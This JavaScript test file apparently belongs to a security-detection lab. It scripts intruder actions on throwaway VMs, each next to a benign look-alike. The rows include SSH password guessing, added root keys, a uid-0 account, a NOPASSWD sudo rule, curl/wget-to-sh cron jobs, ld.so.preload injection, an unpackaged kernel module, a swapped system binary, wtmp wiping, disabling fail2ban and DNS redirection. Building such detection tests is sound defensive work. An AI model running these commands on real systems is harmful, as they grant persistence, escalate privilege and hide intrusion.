// SPDX-License-Identifier: AGPL-3.0-only
// The Security lab's rows for Logins and System changes (ADR-353, ADR-354): what somebody who
// got in would do, by hand, on a throwaway machine, and next to it what packages, Ansible and
// people do every day. The "strangers" are namespaces of the same machine with addresses of the
// documentation's ranges; the accounts, keys and passwords are made here and used nowhere else.
// security-rows.mjs says what the fields mean. More of them here:
//
//   level        how serious the page must call it, where a check has two answers
//   twinFirst    the twin is about the whole machine too: it is done first, and two looks later
//                no finding with these facts may be there
//   answer       nothing else ends it: "Yes, it's ours" ('ours'), or "It's dealt with" ('done')
//   patience     minutes to wait for it, when the agent itself takes its time to be sure
//   after        it turns passwords on, or installs a package, which other rows must not see (what
//                comes within ten minutes of a package counts as the package's): after them
import { apply, APT, NS, sshd, sshdBack } from './security-kit.mjs';

/** New accounts for each run: the log still has the logins of the last one. */
const RUN = (Math.floor(Date.now() / 1000) % 1e7).toString(36);
const who = (name) => `lab-${name}-${RUN}`;

/**
 * Typed where they don't belong, as people do by mistake: none may be in anything WatchLog
 * stores, says or logs (security-lab.mjs looks for them in every answer).
 */
export const PLANTED = [
  `Typed-as-a-name-${RUN}`,
  `comment-of-a-key-${RUN}`,
  `token-in-a-job-${RUN}`,
  `password-in-a-job-${RUN}`,
];
const [TYPED, COMMENT, TOKEN, PASSWORD] = PLANTED;

/** Rows of one machine make their accounts at the same time, and only one can write the files. */
const ALONE = 'flock /run/lab-users';
/** Lima's own user has most of the numbers for containers: without them there is room for all. */
const NO_SUB = '-K SUB_UID_COUNT=0 -K SUB_GID_COUNT=0';

/**
 * A machine's own strangers: `office` is where its people always come from, `away` nobody ever
 * came from. by_key and by_word log in from there, by_screen with a terminal, which is what the
 * list of logins (wtmp) holds; `person` makes an account with both ways in.
 */
const KIT = `mkdir -p /opt/lab
net() { ip netns list | grep -q "^$1" || { ip netns add $1; ip link add lab-$1 type veth peer name eth0 netns $1; ip addr add $2.1/24 dev lab-$1; ip link set lab-$1 up; ip -n $1 addr add $2.9/24 dev eth0; ip -n $1 link set eth0 up; ip -n $1 link set lo up; }; }
net away 198.51.100; net office 192.0.2
[ -f /opt/lab/key ] || ssh-keygen -q -t ed25519 -N '' -C lab -f /opt/lab/key
printf '#!/bin/sh\\necho "$LAB_PASS"\\n' > /opt/lab/pass.sh; chmod 700 /opt/lab/pass.sh
here() { case $1 in away) echo 198.51.100.1;; *) echo 192.0.2.1;; esac; }
SSH="ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -o ConnectTimeout=10"
by_key() { ip netns exec $1 $SSH -i /opt/lab/key -o BatchMode=yes "$2@$(here $1)" true </dev/null; }
by_screen() { ip netns exec $1 $SSH -tt -i /opt/lab/key -o BatchMode=yes "$2@$(here $1)" true </dev/null >/dev/null 2>&1; }
by_word() { LAB_PASS=$3 DISPLAY=:0 SSH_ASKPASS=/opt/lab/pass.sh SSH_ASKPASS_REQUIRE=force ip netns exec $1 $SSH -o PubkeyAuthentication=no -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1 "$2@$(here $1)" true </dev/null 2>/dev/null; }
person() { id $1 >/dev/null 2>&1 || ${ALONE} useradd ${NO_SUB} -m -s /bin/bash $1; h=$(getent passwd $1 | cut -d: -f6); mkdir -p $h/.ssh; cp /opt/lab/key.pub $h/.ssh/authorized_keys; chown -R $1: $h/.ssh; chmod 700 $h/.ssh; chmod 600 $h/.ssh/authorized_keys; echo "$1:lab-only-$1" | ${ALONE} chpasswd; command -v restorecon >/dev/null && restorecon -R $h/.ssh || true; }
`;
/** The accounts of any run, gone with their homes. */
const nobody = (...names) =>
  `for u in $(cut -d: -f1 /etc/passwd | grep -E '^lab-(${names.join('|')})-'); do pkill -KILL -u "$u" 2>/dev/null || true; ${ALONE} userdel -rf "$u" >/dev/null 2>&1 || true; done`;
const passwordsOn = (vm) => sshd(vm, 'PasswordAuthentication yes\\n');
const DROP = '/etc/ssh/sshd_config.d';
const reload = (vm) => `sshd -t && systemctl reload ${vm === 'rocky' ? 'sshd' : 'ssh'}`;
const apt = (...names) => `${APT} install -y ${names.join(' ')} >/dev/null 2>&1`;
const purge = (...names) => `${APT} purge -y ${names.join(' ')} >/dev/null 2>&1 || true`;

/**
 * fail2ban, which lets the lab's strangers go on: others count their tries. Debian 12 writes no
 * auth.log, and without a log it can read it doesn't start.
 */
const FAIL2BAN = `command -v fail2ban-client >/dev/null || ${apt('fail2ban', 'python3-systemd')}
{ printf '[sshd]\\nignoreip = 198.51.100.0/24 192.0.2.0/24\\n'; [ -f /var/log/auth.log ] || echo 'backend = systemd'; } > /etc/fail2ban/jail.d/lab.conf
systemctl enable -q fail2ban; systemctl restart fail2ban; sleep 3; systemctl is-active -q fail2ban`;

/** systemd's resolver goes on asking the servers it once read, until it starts again. */
const asked = '! systemctl is-active -q systemd-resolved || systemctl restart systemd-resolved';

/** A library that does nothing: glibc's own empty one, under another name. */
const NOTHING = `cp $(ls /lib/*-linux-gnu/libutil.so.1 /lib64/libutil.so.1 2>/dev/null | head -1) /usr/local/lib/lab-nothing.so`;
/** A kernel module that does nothing, built here. */
const BUILT_MODULE = `mkdir -p /opt/lab/mod; printf '#include <linux/module.h>\\nstatic int __init a(void){return 0;}\\nstatic void __exit b(void){}\\nmodule_init(a);module_exit(b);MODULE_LICENSE("GPL");MODULE_DESCRIPTION("does nothing");\\n' > /opt/lab/mod/lab_nothing.c
printf 'obj-m := lab_nothing.o\\n' > /opt/lab/mod/Makefile
make -s -C /lib/modules/$(uname -r)/build M=/opt/lab/mod modules >/dev/null 2>&1
install -D -m 0644 /opt/lab/mod/lab_nothing.ko /lib/modules/$(uname -r)/updates/lab_nothing.ko; depmod -a`;

const newKey = `rm -f /opt/lab/new /opt/lab/new.pub; ssh-keygen -q -t ed25519 -N '' -C '${COMMENT}' -f /opt/lab/new;`;
/** The same keys in a file written anew, with a line of its own on top and other comments. */
const sameKeys = (file) => `f=${file}; [ -s $f ] || cat /opt/lab/key.pub > $f
{ echo '# managed by Ansible'; grep -v '^#' $f | sed 's/ lab$/ ansible/'; } > /opt/lab/keys; cat /opt/lab/keys > $f`;

/** The rows of one side; `on` says which machine each one is done on. */
function people(side, on) {
  const node = side === 'kubernetes';
  const turn = (vm) => ({ turn: node ? 'node' : `${vm} ssh` });
  return [
    // ---- Logins ----
    {
      check: 'login_guessing',
      vm: on.guess,
      ...turn(on.guess),
      after: true,
      does: '27 wrong passwords from outside, one of them typed as the name',
      run: `${KIT}${passwordsOn(on.guess)}
n=0; for u in root admin test ubuntu postgres git oracle deploy '${TYPED}'; do for i in 1 2 3; do by_word away "$u" wrong & n=$((n+1)); [ $((n % 5)) = 0 ] && wait; done; done; wait`,
      find: { node: on.guess },
      twin: node ? 'after its fix: keys only' : `${on.quiet}: 40 checks that only open the port`,
      ...(node
        ? { quiet: null }
        : {
            twinVm: on.quiet,
            twinRun: `${KIT}for i in $(seq 40); do ip netns exec office timeout 2 bash -c 'exec 3<>/dev/tcp/192.0.2.1/22; read -t 1 -u 3 x' || true; done`,
            quiet: { node: on.quiet },
          }),
      clean: sshdBack(on.guess),
    },
    {
      check: 'login_after_guessing',
      vm: on.guess,
      ...turn(on.guess),
      after: true,
      does: '14 wrong passwords from outside, then the right one',
      run: `${KIT}person ${who('hit')}; ${passwordsOn(on.guess)}
for i in $(seq 14); do by_word away ${who('hit')} wrong-$i & [ $((i % 5)) = 0 ] && wait; done; wait
by_word away ${who('hit')} lab-only-${who('hit')}`,
      find: { user: who('hit'), addr: '198.51.100.9' },
      twin: 'somebody of the team mistypes three times, then gets it right',
      twinRun: `${KIT}person ${who('slip')}; ${passwordsOn(on.guess)}
for i in 1 2 3; do by_word office ${who('slip')} wrong || true; done; by_word office ${who('slip')} lab-only-${who('slip')}`,
      quiet: { user: who('slip') },
      says: { 0: new RegExp(`Accepted password for ${who('hit')} from 198\\.51\\.100\\.9`) },
      answer: 'done',
      clean: `${nobody('hit', 'slip')}\n${sshdBack(on.guess)}`,
    },
    {
      check: 'login_new_network',
      vm: on.login,
      does: 'a login with a key from a network this account never came from',
      run: `${KIT}person ${who('far')}; by_key away ${who('far')}`,
      find: { user: who('far'), addr: '198.51.100.9', way: 'key' },
      twin: 'a new colleague logs in from the office',
      twinRun: `${KIT}person ${who('near')}; by_key office ${who('near')}`,
      quiet: { user: who('near') },
      says: { 0: new RegExp(`Accepted publickey for ${who('far')} from 198\\.51\\.100\\.9`) },
      answer: 'ours',
      clean: nobody('far', 'near'),
    },
    {
      check: 'login_root',
      vm: on.root,
      ...(node ? { turn: 'root’s keys' } : {}), // its twin's sudo rule isn't sudoers_changed's
      does: 'root logs in from outside, with a key',
      run: `${KIT}by_key away root`,
      find: { user: 'root', way: 'key' },
      twin: 'a colleague logs in from the office and uses sudo',
      twinRun: `${KIT}person ${who('sudo')}; echo '${who('sudo')} ALL=(root) NOPASSWD: /usr/bin/id' > /etc/sudoers.d/lab-twin; ip netns exec office $SSH -i /opt/lab/key -o BatchMode=yes ${who('sudo')}@192.0.2.1 sudo -n id </dev/null >/dev/null`,
      quiet: { user: who('sudo') },
      says: { 0: /Accepted publickey for root from 198\.51\.100\.9/ },
      answer: 'ours',
      clean: `rm -f /etc/sudoers.d/lab-twin\n${nobody('sudo')}`,
    },
    {
      check: 'login_password_unusual',
      vm: on.guess,
      ...turn(on.guess),
      after: true,
      does: 'an account that uses its key every day logs in with a password',
      run: `${KIT}${passwordsOn(on.guess)}; by_word office lab-day lab-only-lab-day`,
      find: { user: 'lab-day' },
      twin: 'another one uses its key, as always',
      twinRun: `${KIT}by_key office lab-other`,
      quiet: { user: 'lab-other' },
      says: { 0: /Accepted password for lab-day from 192\.0\.2\.9/ },
      answer: 'ours',
      clean: sshdBack(on.guess),
    },
    node
      ? {
          check: 'ssh_key_new',
          vm: on.key,
          twinFirst: { user: 'root' },
          does: 'one more SSH key for root',
          run: `${newKey} cat /opt/lab/new.pub >> /root/.ssh/authorized_keys`,
          find: { user: 'root', type: 'ED25519', root: true },
          twin: 'Ansible writes root’s keys once more',
          twinRun: `${sameKeys('/root/.ssh/authorized_keys')}`,
          says: { 0: /256 SHA256:/ },
          clean: `sed -i '/comment-of-a-key/d' /root/.ssh/authorized_keys; rm -f /opt/lab/new /opt/lab/new.pub`,
        }
      : {
          check: 'ssh_key_new',
          vm: on.key,
          does: 'one more SSH key for an account',
          run: `${newKey} cat /opt/lab/new.pub >> ~lab-day/.ssh/authorized_keys`,
          find: { user: 'lab-day', type: 'ED25519', line: 2 },
          twin: 'Ansible writes another account’s keys once more',
          twinRun: sameKeys('~lab-other/.ssh/authorized_keys'),
          quiet: { user: 'lab-other' },
          says: { 0: /256 SHA256:/ },
          clean: `sed -i '/comment-of-a-key/d' ~lab-day/.ssh/authorized_keys; rm -f /opt/lab/new /opt/lab/new.pub`,
        },
    // ---- System changes ----
    {
      check: 'user_new',
      vm: on.user,
      does: 'somebody makes an account with a shell',
      run: `${ALONE} useradd ${NO_SUB} -m -s /bin/bash ${who('made')}`,
      find: { user: who('made') },
      twin: 'a program’s own account, which can’t log in',
      twinRun: `${ALONE} useradd --system -s /usr/sbin/nologin ${who('daemon')}`,
      quiet: { user: who('daemon') },
      says: { 0: new RegExp(who('made')) },
      clean: nobody('made', 'daemon'),
    },
    {
      check: 'user_admin',
      vm: on.admin,
      does: 'an account that was there gets into the group for admins',
      run: `${ALONE} usermod -aG ${on.admin === 'rocky' ? 'wheel' : 'sudo'} lab-day`,
      find: { user: 'lab-day', group: on.admin === 'rocky' ? 'wheel' : 'sudo' },
      twin: 'another one gets into the group for games',
      twinRun: `${ALONE} usermod -aG games lab-other`,
      quiet: { user: 'lab-other' },
      says: { 0: on.admin === 'rocky' ? /\(wheel\)/ : /\(sudo\)/ },
      clean: `${ALONE} gpasswd -d lab-day ${on.admin === 'rocky' ? 'wheel' : 'sudo'} >/dev/null 2>&1 || true; ${ALONE} gpasswd -d lab-other games >/dev/null 2>&1 || true`,
    },
    {
      check: 'user_admin',
      vm: on.user,
      does: 'a second account with root’s number',
      run: `${ALONE} useradd -o -u 0 -g 0 -M -d /root -s /bin/bash ${who('zero')}`,
      find: { user: who('zero'), group: 'uid0' },
      level: 'break-in',
      twin: 'an account with an ordinary number and no shell',
      twinRun: `${ALONE} useradd ${NO_SUB} -s /usr/sbin/nologin ${who('plain')}`,
      quiet: { user: who('plain') },
      says: { 0: new RegExp(`${who('zero')}:x:0:0:`) },
      clean: `for u in $(cut -d: -f1 /etc/passwd | grep '^lab-zero-'); do ${ALONE} userdel -f "$u" >/dev/null 2>&1 || true; done\n${nobody('plain')}`,
    },
    {
      check: 'cron_downloads',
      vm: on.cron,
      does: 'a job that runs what it downloads, with a token in its line',
      run: `printf '30 4 31 2 * root curl -fsS -H "Authorization: Bearer ${TOKEN}" http://127.0.0.1:9/x | sh\\n' > /etc/cron.d/lab-update`,
      find: { file: '/etc/cron.d/lab-update', how: 'runs' },
      level: 'break-in',
      twin: 'certbot’s job and a backup',
      twinRun: `printf '0 */12 31 2 * root test -x /usr/bin/certbot && certbot -q renew\\n' > /etc/cron.d/lab-certbot
printf '15 3 31 2 * root PGPASSWORD=${PASSWORD} pg_dump shop | gzip > /var/backups/shop.gz\\n' > /etc/cron.d/lab-backup`,
      quiet: [{ file: '/etc/cron.d/lab-certbot' }, { file: '/etc/cron.d/lab-backup' }],
      says: { 0: /curl .* \| sh/ },
      clean:
        'rm -f /etc/cron.d/lab-update /etc/cron.d/lab-certbot /etc/cron.d/lab-backup /root/lab-update.cron',
    },
    {
      check: 'cron_downloads',
      vm: on.user,
      does: 'a job of an ordinary account that runs a program in /var/tmp',
      run: `printf '30 4 31 2 * /var/tmp/.lab/job\\n' | crontab -u lab-day -`,
      find: { how: 'temp' },
      level: 'break-in',
      twin: 'one that cleans the account’s own folder',
      twinRun: `printf '30 4 31 2 * find /home/lab-other/tmp -mtime +7 -delete\\n' | crontab -u lab-other -`,
      quiet: { name: 'find' },
      says: { 0: /\/var\/tmp\/\.lab\/job/ },
      words: 'crontab -r -u lab-day',
      clean:
        'crontab -r -u lab-day 2>/dev/null || true; crontab -r -u lab-other 2>/dev/null || true',
      blindOnNode: true,
    },
    {
      check: 'service_new',
      vm: on.unit,
      after: node,
      does: 'a service of nobody’s package starts with the machine',
      run: `printf '[Unit]\\nDescription=lab\\n[Service]\\nExecStart=/bin/sleep 1d\\n[Install]\\nWantedBy=multi-user.target\\n' > /etc/systemd/system/lab-helper.service; systemctl daemon-reload; systemctl enable -q --now lab-helper`,
      find: { name: 'lab-helper.service' },
      twin: 'a package brings its service, and somebody turns one on',
      twinRun: `${apt('haveged')}; systemctl enable -q --now haveged`,
      quiet: { name: 'haveged.service' },
      says: { 0: /ExecStart=\/bin\/sleep 1d/ },
      clean: `systemctl disable -q --now lab-helper 2>/dev/null || true; rm -f /etc/systemd/system/lab-helper.service; systemctl daemon-reload; ${purge('haveged')}`,
    },
    {
      check: 'ld_preload',
      vm: on.preload,
      ...(node ? { turn: 'node' } : { turn: on.preload }),
      restarts: true,
      does: 'a library is loaded into every program',
      run: `${NOTHING}; echo /usr/local/lib/lab-nothing.so > /etc/ld.so.preload`,
      find: { file: '/usr/local/lib/lab-nothing.so' },
      level: 'break-in',
      twin: 'one service loads the same library, for itself only',
      twinFirst: { node: on.preload },
      twinRun: `${NOTHING}
mkdir -p /etc/systemd/system/systemd-timesyncd.service.d; printf '[Service]\\nEnvironment=LD_PRELOAD=/usr/local/lib/lab-nothing.so\\n' > /etc/systemd/system/systemd-timesyncd.service.d/lab.conf; systemctl daemon-reload; systemctl restart systemd-timesyncd`,
      says: { 0: /lab-nothing\.so/ },
      clean: `rm -f /etc/ld.so.preload /root/ld.so.preload.found /usr/local/lib/lab-nothing.so /etc/systemd/system/systemd-timesyncd.service.d/lab.conf; systemctl daemon-reload; systemctl restart systemd-timesyncd`,
    },
    {
      check: 'kernel_module_new',
      vm: on.module,
      does: 'a kernel module that no package brought',
      run: `${BUILT_MODULE}; modprobe lab_nothing`,
      find: { name: 'lab_nothing' },
      twin: 'one of the kernel’s own is loaded',
      twinRun: 'modprobe dummy',
      quiet: { name: 'dummy' },
      says: { 0: /description: +does nothing/ },
      clean:
        'modprobe -r lab_nothing 2>/dev/null || true; rm -f /lib/modules/$(uname -r)/updates/lab_nothing.ko; depmod -a',
    },
    {
      check: 'system_file_replaced',
      vm: on.file,
      patience: 8,
      does: 'a program of the system is another one than its package brought',
      run: `cp -p /usr/bin/vmstat /opt/lab/vmstat; printf 'x' >> /usr/bin/vmstat; touch -r /opt/lab/vmstat /usr/bin/vmstat`,
      find: { file: '/usr/bin/vmstat' },
      level: 'break-in',
      twin: 'the team’s own tool beside it, and one put in its place with dpkg-divert',
      twinRun: `cp /usr/bin/uptime /usr/local/bin/vmstat
dpkg-divert --quiet --local --rename --divert /usr/bin/pmap.distrib --add /usr/bin/pmap 2>/dev/null; cp /usr/bin/uptime /usr/bin/pmap`,
      quiet: [{ file: '/usr/local/bin/vmstat' }, { file: '/usr/bin/pmap' }],
      // dpkg -V ends with 1 when something differs, which is what it is asked.
      says: { 0: /^\?\?5\S*\s+\/usr\/bin\/vmstat$/m },
      clean: `rm -f /usr/local/bin/vmstat; if dpkg-divert --list /usr/bin/pmap | grep -q pmap.distrib; then rm -f /usr/bin/pmap; dpkg-divert --quiet --local --rename --remove /usr/bin/pmap; fi
if dpkg -V procps | grep -q '/usr/bin/vmstat$'; then cp -p /opt/lab/vmstat /usr/bin/vmstat; fi`,
    },
    {
      check: 'sshd_config_changed',
      vm: on.sshd,
      turn: on.sshd,
      does: 'SSH may open network tunnels, and takes more tries',
      run: `printf 'PermitTunnel yes\\nMaxAuthTries 9\\n' > ${DROP}/40-lab.conf; ${reload(on.sshd)}`,
      find: { node: on.sshd, moved: ['permittunnel'] },
      twin: 'a comment and an old value are written into it, and it is loaded again',
      twinFirst: { node: on.sshd },
      twinRun: `printf '# checked by the lab\\nPermitTunnel no\\n' > ${DROP}/40-lab.conf; ${reload(on.sshd)}`,
      words: `rm -f ${DROP}/40-lab.conf`,
      clean: `rm -f ${DROP}/40-lab.conf; systemctl reload ssh 2>/dev/null || systemctl reload sshd`,
    },
    {
      check: 'sudoers_changed',
      vm: on.sudo,
      turn: node ? 'root’s keys' : on.sudo,
      does: 'one more account may do everything without a password',
      run: `printf 'lab-day ALL=(ALL) NOPASSWD: ALL\\n' > /etc/sudoers.d/90-lab; chmod 440 /etc/sudoers.d/90-lab`,
      find: { node: on.sudo },
      twin: 'the same rules are written once more, with a comment',
      twinFirst: { node: on.sudo },
      twinRun: `printf '# nothing here\\n' > /etc/sudoers.d/91-lab-note; chmod 440 /etc/sudoers.d/91-lab-note; cat /etc/sudoers > /opt/lab/sudoers; cat /opt/lab/sudoers > /etc/sudoers`,
      says: { 0: /lab-day ALL=\(ALL\) NOPASSWD: ALL/ },
      words: 'rm -f /etc/sudoers.d/90-lab',
      clean: 'rm -f /etc/sudoers.d/90-lab /etc/sudoers.d/91-lab-note',
    },
    {
      check: 'login_log_emptied',
      // Where the kernel shows who did it, it is told once, with the program (ADR-355).
      or: 'logs_wiped',
      vm: on.log,
      ...(node ? { turn: 'the node’s logs' } : {}),
      does: 'the list of logins is emptied',
      run: ': > /var/log/wtmp',
      find: { file: 'wtmp', node: on.log },
      twin: 'the daily cleanup of the logs, before it, and then a login',
      twinFirst: { node: on.log },
      // An empty list can't be emptied: somebody logs in after the cleanup.
      twinRun: `${KIT}logrotate -f /etc/logrotate.conf >/dev/null 2>&1 || true; journalctl -q --rotate; by_screen office lab-other; [ -s /var/log/wtmp ]`,
      answer: 'ours',
      clean: ':',
    },
    {
      check: 'security_service_stopped',
      vm: on.guard,
      patience: 10,
      does: 'fail2ban is turned off',
      run: 'systemctl disable -q --now fail2ban',
      find: { name: 'fail2ban' },
      twin: 'it is restarted, as an update does, and a program that isn’t about security stops',
      twinFirst: { node: on.guard },
      twinRun:
        'systemctl restart fail2ban; systemctl stop systemd-timesyncd; sleep 20; systemctl start systemd-timesyncd',
      // systemctl status ends with 3 for a service that doesn't run.
      says: { 0: /inactive \(dead\)/ },
      clean: 'systemctl enable -q --now fail2ban',
    },
    {
      check: 'dns_changed',
      vm: on.dns,
      does: 'somebody else answers for names',
      run: `cp -P --remove-destination /etc/resolv.conf /opt/lab/resolv.conf; cat /etc/resolv.conf > /opt/lab/resolv.text; rm -f /etc/resolv.conf; { echo 'nameserver 192.0.2.53'; cat /opt/lab/resolv.text; } > /etc/resolv.conf`,
      find: { node: on.dns, servers: ['192.0.2.0/24'] },
      twin: 'the network gives the same ones again',
      twinFirst: { node: on.dns },
      twinRun:
        'networkctl renew eth0 2>/dev/null || systemctl reload NetworkManager 2>/dev/null || true',
      says: { 0: /nameserver 192\.0\.2\.53/ },
      words: `rm -f /etc/resolv.conf; cp -P /opt/lab/resolv.conf /etc/resolv.conf; ${asked}`,
      clean: `! grep -q 192.0.2.53 /etc/resolv.conf || { rm -f /etc/resolv.conf; cp -P /opt/lab/resolv.conf /etc/resolv.conf; ${asked}; }`,
    },
  ].map((row) => ({ side, ...row }));
}

export const PEOPLE = [
  ...people('servers', {
    guess: 'ubuntu',
    quiet: 'debian',
    login: 'debian',
    root: 'debian',
    key: 'debian',
    user: 'rocky',
    admin: 'debian',
    cron: 'debian',
    unit: 'ubuntu',
    preload: 'debian',
    module: 'ubuntu',
    file: 'debian',
    sshd: 'rocky',
    sudo: 'rocky',
    log: 'ubuntu',
    guard: 'debian',
    dns: 'rocky',
  }),
  ...people('kubernetes', new Proxy({}, { get: () => 'node' }))
    // Other accounts' own crontabs aren't readable for a node's agent: it says that it couldn't look.
    .filter((row) => !row.blindOnNode),
  {
    check: 'cron_downloads',
    side: 'kubernetes',
    vm: 'node',
    does: 'a CronJob that runs what it downloads',
    run: apply(cronJob('lab-fetch', ['sh', '-c', 'wget -qO- http://127.0.0.1:9/x | sh'])),
    find: { namespace: NS, name: 'lab-fetch', how: 'runs' },
    level: 'odd',
    twin: 'one that makes a backup',
    twinRun: apply(cronJob('lab-dump', ['sh', '-c', 'pg_dump shop | gzip > /backup/shop.gz'])),
    quiet: { name: 'lab-dump' },
    says: { 0: /lab-fetch/ },
    clean: `kubectl -n ${NS} delete cronjob lab-fetch lab-dump --ignore-not-found >/dev/null`,
  },
];

/** A CronJob for the 31st of February: it never runs. */
function cronJob(name, command) {
  const container = { name: 'main', image: 'public.ecr.aws/docker/library/alpine:3.22', command };
  return {
    apiVersion: 'batch/v1',
    kind: 'CronJob',
    metadata: { name, namespace: NS },
    spec: {
      schedule: '0 0 31 2 *',
      jobTemplate: {
        spec: { template: { spec: { restartPolicy: 'Never', containers: [container] } } },
      },
    },
  };
}

/** What people and programs do every day and which looks a little like the rows. */
export const PEOPLE_DAY = [
  {
    vm: 'debian',
    does: 'a package brings an account, a job and a service, and goes again',
    run: `${apt('sysstat')}; sleep 90; ${purge('sysstat')}`,
  },
  {
    vm: 'debian',
    does: 'Ansible writes the same keys, sudo rules and SSH settings again',
    run: 'for f in /etc/sudoers.d/* /etc/ssh/sshd_config; do cp -p $f /tmp/lab-same; cat /tmp/lab-same > $f; done; rm -f /tmp/lab-same; systemctl reload ssh',
  },
  {
    vm: 'rocky',
    does: 'somebody logs in from the office, with the key',
    run: `${KIT}by_key office lab-day`,
  },
  {
    vm: 'node',
    does: 'a deploy rolls out, and a job that tidies up is planned',
    run: `kubectl -n ${NS} rollout restart deployment/lab-shop >/dev/null
${apply(cronJob('lab-tidy', ['find', '/tmp', '-mtime', '+7', '-delete']))}
sleep 90; kubectl -n ${NS} delete cronjob lab-tidy --ignore-not-found >/dev/null`,
  },
];

/**
 * What a machine needs before its rows: people who come from the office every day, a key for root
 * as most servers have one, a guard.
 */
export const PEOPLE_READY = (vm) => `${KIT}person lab-day; person lab-other
mkdir -p /root/.ssh; chmod 700 /root/.ssh; touch /root/.ssh/authorized_keys; grep -v '^#' /root/.ssh/authorized_keys | grep -qF "$(cut -d' ' -f2 /opt/lab/key.pub)" || cat /opt/lab/key.pub >> /root/.ssh/authorized_keys; chmod 600 /root/.ssh/authorized_keys; command -v restorecon >/dev/null && restorecon -R /root/.ssh || true
by_key office lab-day; by_key office lab-other; by_key office lab-day
${vm === 'ubuntu' || vm === 'node' ? `[ -d /lib/modules/$(uname -r)/build ] && command -v make >/dev/null && command -v gcc >/dev/null || ${apt('linux-headers-$(uname -r)', 'make', 'gcc')}` : ''}
${vm === 'debian' || vm === 'node' ? FAIL2BAN : ''}`;
